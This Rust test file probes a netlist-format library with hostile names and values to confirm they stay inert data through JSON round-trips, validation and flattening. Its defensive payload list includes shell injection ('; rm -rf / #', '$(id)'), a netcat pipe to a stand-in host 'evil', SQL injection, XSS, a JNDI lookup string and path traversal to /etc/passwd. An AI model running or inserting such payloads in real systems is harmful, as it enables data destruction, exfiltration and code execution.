//! Probes for the injection / encoding / concurrency / misc weakness classes.
//!
//! The library has no shell, SQL, HTML, eval, regex, filesystem, crypto or
//! decompression code, so for most of these classes the attack is "can a
//! hostile *name* or *value* turn into something other than inert data?". Each
//! test runs the attack and pins the observed result. Tests whose comment
//! starts with `OBSERVED:` record surprising-but-acceptable behaviour.

use gate_netlist_format::{Instance, Module, NetSlice, Netlist, Port};
use serde_json::json;
use std::sync::Arc;

/// Hostile strings, all <= MAX_NAME_LEN bytes.
const NASTY: &[&str] = &[
    "../../etc/passwd",
    "/etc/passwd",
    "C:\\Windows\\system32\\cmd.exe",
    "..\\..\\x",
    "a/../b",
    "; rm -rf / #",
    "$(id)",
    "`id`",
    "| nc evil 4444",
    "'; DROP TABLE nets;--",
    "\" OR \"1\"=\"1",
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "eval(\"1+1\")",
    "{{7*7}}",
    "${jndi:ldap://evil/x}",
    "%s%s%s%n",
    "{}{0}{name}",
    "__proto__",
    "constructor",
    "line1\nline2",
    "cr\rlf\r\n",
    "nul\0byte",
    "\x1b[31mred\x1b[0m",
    "\x07bell",
    "tab\tsep",
    "\u{202E}rtl override",
    "\u{200B}zero width",
    "\u{FEFF}bom",
    "emoji \u{1F4A5}\u{1F9E8}",
    "e\u{301}\u{301}\u{301}\u{301}",
    "ｆｕｌｌｗｉｄｔｈ",
];

fn netlist_with_name(name: &str) -> Netlist {
    // `name` is used as module, port, instance and (with a suffix) net name.
    let mut child = Module::new(name);
    child
        .ports
        .push(Port::new(name, gate_netlist_format::Direction::Input, 1));
    child
        .nets
        .push(gate_netlist_format::Net::new(format!("{name}2"), 1));
    let mut top = Module::new("top");
    top.ports
        .push(Port::new("a", gate_netlist_format::Direction::Input, 1));
    top.instances
        .push(Instance::new(name, name).connect(name, NetSlice::single("a", 0)));
    let mut nl = Netlist::new("top");
    nl.modules.insert(name.to_string(), child);
    nl.modules.insert("top".into(), top);
    nl
}

#[test]
fn cwe78_89_22_94_117_116_hostile_names_are_inert_data() {
    for name in NASTY {
        let nl = netlist_with_name(name);
        // survive JSON out and in, unchanged
        let text = nl.to_json().unwrap();
        let back = Netlist::from_json(&text).unwrap_or_else(|e| panic!("{name:?}: {e}"));
        assert_eq!(back, nl, "{name:?}");
        // validate and flatten run; the name is only ever compared and concatenated
        let r = nl.validate();
        assert!(r.ok(), "{name:?}: {:?}", r.errors);
        let flat = nl.flatten().unwrap();
        let top = &flat.modules["top"];
        assert!(top.nets.iter().any(|n| n.name == format!("{name}_{name}2")));
        // the flat netlist round-trips too
        let again = Netlist::from_json(&flat.to_json().unwrap()).unwrap();
        assert_eq!(again, flat);
    }
}

#[test]
fn cwe117_diagnostics_never_contain_raw_control_characters() {
    // Names end up in messages. Whatever they contain, the message text that
    // reaches a log or terminal must have no raw control characters or bidi
    // overrides (so a name cannot forge a log line or recolour a terminal).
    for name in NASTY {
        let mut m = Module::new(*name);
        m.ports
            .push(Port::new(*name, gate_netlist_format::Direction::Input, 1));
        // every rule that echoes names: unknown cell, unconnected pin, bad pin, bad net, bad bit
        m.instances.push(Instance::new(*name, *name));
        m.instances
            .push(Instance::new(*name, "BUF").connect(*name, NetSlice::single(*name, 9)));
        m.instances
            .push(Instance::new(*name, "BUF").connect("A", NetSlice::single(*name, 9)));
        let mut nl = Netlist::new(*name);
        nl.modules.insert(name.to_string(), m);
        let r = nl.validate();
        assert!(!r.errors.is_empty());
        let mut msgs: Vec<String> = r.errors.iter().chain(r.warnings.iter()).cloned().collect();
        msgs.push(nl.flatten().unwrap_err().to_string());
        for msg in msgs {
            for c in msg.chars() {
                assert!(
                    !c.is_control()
                        && !matches!(c, '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{FEFF}'),
                    "{name:?}: raw {c:?} in {msg:?}"
                );
            }
        }
    }
}

#[test]
fn cwe117_exact_escaping_of_a_forged_log_line() {
    let mut m = Module::new("t");
    m.instances
        .push(Instance::new("x\n[ERROR] forged", "MYSTERY"));
    let mut nl = Netlist::new("t");
    nl.modules.insert("t".into(), m);
    let r = nl.validate();
    // OBSERVED: control characters are shown as \u{..} escapes, so the
    // message stays on one line and the forged text is visibly inert.
    assert!(
        r.errors
            .iter()
            .any(|e| e.contains(r"x\u{a}[ERROR] forged") && !e.contains('\n')),
        "{:?}",
        r.errors
    );
    let e = nl.flatten().unwrap_err().to_string();
    assert!(
        e.contains(r"x\u{a}[ERROR] forged") && !e.contains('\n'),
        "{e}"
    );
}

#[test]
fn cwe117_overlong_messages_are_truncated() {
    // A module name far over MAX_NAME_LEN (programmatic) is echoed in many
    // messages; each is cut to a bounded length instead of amplifying.
    let long = "n".repeat(100_000);
    let mut m = Module::new(long.clone());
    m.instances.push(Instance::new("i", "MYSTERY"));
    let mut nl = Netlist::new(long.clone());
    nl.modules.insert(long, m);
    let r = nl.validate();
    for e in &r.errors {
        assert!(
            e.chars().count() <= gate_netlist_format::MAX_MESSAGE_CHARS + 1,
            "{}",
            e.len()
        );
    }
    assert!(nl.flatten().unwrap_err().to_string().chars().count() <= 1100);
}

#[test]
fn cwe79_116_json_output_encoding() {
    let mut m = Module::new("t");
    m.ports.push(Port::new(
        "<script>alert(1)</script>&\"'\u{0}\u{1b}",
        gate_netlist_format::Direction::Input,
        1,
    ));
    let mut nl = Netlist::new("t");
    nl.modules.insert("t".into(), m);
    let text = nl.to_json().unwrap();
    // Control characters and quotes are always escaped (valid JSON out).
    assert!(text.contains(r"\u0000") && text.contains(r"\u001b") && text.contains(r#"\""#));
    assert!(!text.contains('\0') && !text.contains('\u{1b}'));
    // OBSERVED: serde_json does not HTML-escape `<`, `>` or `&`. The output
    // is JSON, not HTML; a caller embedding it in a page must escape it.
    assert!(text.contains("<script>"));
    assert_eq!(Netlist::from_json(&text).unwrap(), nl);
}

#[test]
fn cwe116_unicode_escape_edge_cases_in_input() {
    // Lone surrogates are not valid Rust strings: refused, not repaired.
    for s in [r#""\ud800""#, r#""\udc00""#, r#""\ud800\u0041""#] {
        let text = format!(r#"{{"format":"HNL","top":{s},"modules":{{}}}}"#);
        assert!(Netlist::from_json(&text).is_err(), "{s}");
    }
    // A valid surrogate pair and escapes decode to the real characters.
    let nl =
        Netlist::from_json(r#"{"format":"HNL","top":"\ud83d\udca5\u0000","modules":{}}"#).unwrap();
    assert_eq!(nl.top, "\u{1F4A5}\0");
}

#[test]
fn cwe22_a_filename_is_not_a_document() {
    // from_json takes JSON text, never a path: handing it a path string is
    // just invalid JSON (nothing is opened or read).
    for p in [
        "/etc/passwd",
        "../../etc/shadow",
        "file:///etc/passwd",
        "C:\\boot.ini",
    ] {
        let e = Netlist::from_json(p).unwrap_err();
        assert!(
            matches!(e, gate_netlist_format::NetlistError::Json(_)),
            "{p}"
        );
    }
}

#[test]
fn cwe94_1321_843_parameters_are_inert_json() {
    let mut i = Instance::new("g", "BUF");
    i.parameters
        .insert("code".into(), json!("eval(process.exit(1))"));
    i.parameters
        .insert("__proto__".into(), json!({"polluted": true}));
    i.parameters
        .insert("t".into(), json!({"$type": "Evil", "@class": "x"}));
    let mut m = Module::new("t");
    m.ports
        .push(Port::new("a", gate_netlist_format::Direction::Input, 1));
    m.nets.push(gate_netlist_format::Net::new("y", 1));
    i = i
        .connect("A", NetSlice::single("a", 0))
        .connect("Y", NetSlice::single("y", 0));
    m.instances.push(i);
    let mut nl = Netlist::new("t");
    nl.modules.insert("t".into(), m);
    let flat = nl.flatten().unwrap();
    assert_eq!(flat, nl); // carried through untouched, never interpreted
    assert!(nl.validate().ok());
}

#[test]
fn cwe843_type_confusion_between_json_types() {
    // every JSON type where another is required
    for (field, wrong) in [
        ("width", "true"),
        ("width", "[1]"),
        ("width", "{\"n\":1}"),
        ("width", "\"1\""),
        ("name", "1"),
        ("name", "[\"a\"]"),
        ("dir", "true"),
        ("dir", "0"),
    ] {
        let text = format!(
            r#"{{"format":"HNL","top":"t","modules":{{"t":{{"ports":[{{"name":"a","dir":"input","width":1,"{field}":{wrong}}}]}}}}}}"#
        );
        assert!(Netlist::from_json(&text).is_err(), "{field}={wrong}");
    }
    assert!(Netlist::from_json(r#"{"format":"HNL","top":"t","modules":{"t":{"instances":[{"name":"g","type":"BUF","connections":{"A":{"net":"a","bits":[true]}}}]}}}"#).is_err());
}

#[test]
fn cwe1333_regex_shaped_names_cost_nothing_special() {
    // No regular expressions anywhere (R12 naming is not implemented), so the
    // classic ReDoS inputs are just strings of bounded length.
    let evil = format!("{}!", "a".repeat(200));
    for name in [
        evil.as_str(),
        "(a+)+$",
        "(a|aa)+",
        "^(([a-z])+.)+[A-Z]([a-z])+$",
    ] {
        let nl = netlist_with_name(name);
        assert!(nl.validate().ok());
        assert!(nl.flatten().is_ok());
    }
}

#[test]
fn cwe409_no_decompression_and_a_bomb_shaped_document_is_bounded() {
    // The library decompresses nothing. The closest analogue is a tiny,
    // highly repetitive document that expands to a huge structure: that is
    // the width/bits/cells budget (see the CWE-400/770 tests). Here: a
    // megabyte of padding is parsed in linear time and refused/accepted
    // by size alone.
    let pad = " ".repeat(1 << 20);
    let text = format!(r#"{pad}{{"format":"HNL","top":"t","modules":{{}}}}{pad}"#);
    assert!(Netlist::from_json(&text).is_ok());
}

#[test]
fn bom_and_non_utf8_input() {
    // OBSERVED: a UTF-8 byte-order mark makes the document invalid JSON for
    // serde_json (it does not skip it): a clean Err, not a misparse.
    let with_bom = "\u{FEFF}{\"format\":\"HNL\",\"top\":\"t\",\"modules\":{}}";
    assert!(Netlist::from_json(with_bom).is_err());
    // `from_json` takes &str, so non-UTF-8 bytes cannot reach it; a caller
    // must decode first. Lossy decoding turns bad bytes into U+FFFD, which is
    // then just an (inert) name character.
    let bytes: Vec<u8> =
        b"{\"format\":\"HNL\",\"top\":\"\xC0\xAF\xED\xA0\x80\",\"modules\":{}}".to_vec();
    assert!(std::str::from_utf8(&bytes).is_err());
    let nl = Netlist::from_json(&String::from_utf8_lossy(&bytes)).unwrap();
    assert!(nl.top.contains('\u{FFFD}'));
}

#[test]
fn numbers_floats_negatives_and_beyond_u64() {
    for lit in [
        "1.0",
        "1.5",
        "-0",
        "-1",
        "1e2",
        "1E+2",
        "18446744073709551616",
        "99999999999999999999999999999999",
        "0.0000001",
    ] {
        let text = format!(
            r#"{{"format":"HNL","top":"t","modules":{{"t":{{"ports":[{{"name":"a","dir":"input","width":{lit}}}]}}}}}}"#
        );
        assert!(Netlist::from_json(&text).is_err(), "width {lit}");
    }
}

#[test]
fn duplicate_keys_which_value_wins() {
    // Struct fields: rejected (see the CWE-502 tests). OBSERVED: map keys
    // (module names, pin names): the LAST occurrence wins, silently.
    let text = r#"{"format":"HNL","top":"t","modules":{"t":{"instances":[
        {"name":"g","type":"BUF","connections":{"A":{"net":"x","bits":[0]},"A":{"net":"y","bits":[0]}}}]}}}"#;
    let nl = Netlist::from_json(text).unwrap();
    assert_eq!(nl.modules["t"].instances[0].connections["A"].net, "y");
}

#[test]
fn cwe362_shared_netlist_can_be_analysed_from_many_threads() {
    // Netlist is plain owned data (Send + Sync) and every API takes &self,
    // so concurrent use needs no locking and cannot race; the results must
    // all agree.
    fn assert_send_sync<T: Send + Sync>() {}
    assert_send_sync::<Netlist>();
    let nl = Arc::new(netlist_with_name("x"));
    let expect = nl.flatten().unwrap();
    let handles: Vec<_> = (0..8)
        .map(|_| {
            let nl = Arc::clone(&nl);
            std::thread::spawn(move || (nl.validate().ok(), nl.flatten().unwrap()))
        })
        .collect();
    for h in handles {
        let (ok, flat) = h.join().unwrap();
        assert!(ok);
        assert_eq!(flat, expect);
    }
}

#[test]
fn cwe367_no_check_result_is_cached_between_calls() {
    // The library never touches the filesystem, and it keeps no state between
    // calls: validate, then mutate, then flatten sees the mutation, so a
    // check-then-use gap cannot be exploited through stale cached results.
    let mut nl = netlist_with_name("x");
    assert!(nl.validate().ok());
    nl.modules.get_mut("top").unwrap().instances[0].cell_type = "MYSTERY".into();
    assert!(nl.flatten().is_err());
    assert!(!nl.validate().ok());
}

#[test]
fn cwe476_415_416_no_pointer_misuse_is_reachable_from_the_fuzz_corpus() {
    // Safe Rust, `forbid(unsafe_code)`: no raw pointers to null, free or reuse.
    // The residual analogue is a panicking unwrap/expect/index on hostile
    // input; the seeded fuzzers in hostile_fuzz.rs drive thousands of mutants
    // through every entry point under catch_unwind. Here: the degenerate
    // shapes by hand.
    let empty = Netlist::new("t");
    assert!(!empty.validate().ok());
    assert!(empty.flatten().is_err());
    let mut nl = Netlist::new("t");
    nl.modules.insert("t".into(), Module::new("t"));
    assert!(nl.validate().ok());
    assert_eq!(nl.flatten().unwrap(), nl);
    let _ = nl.stats();
}
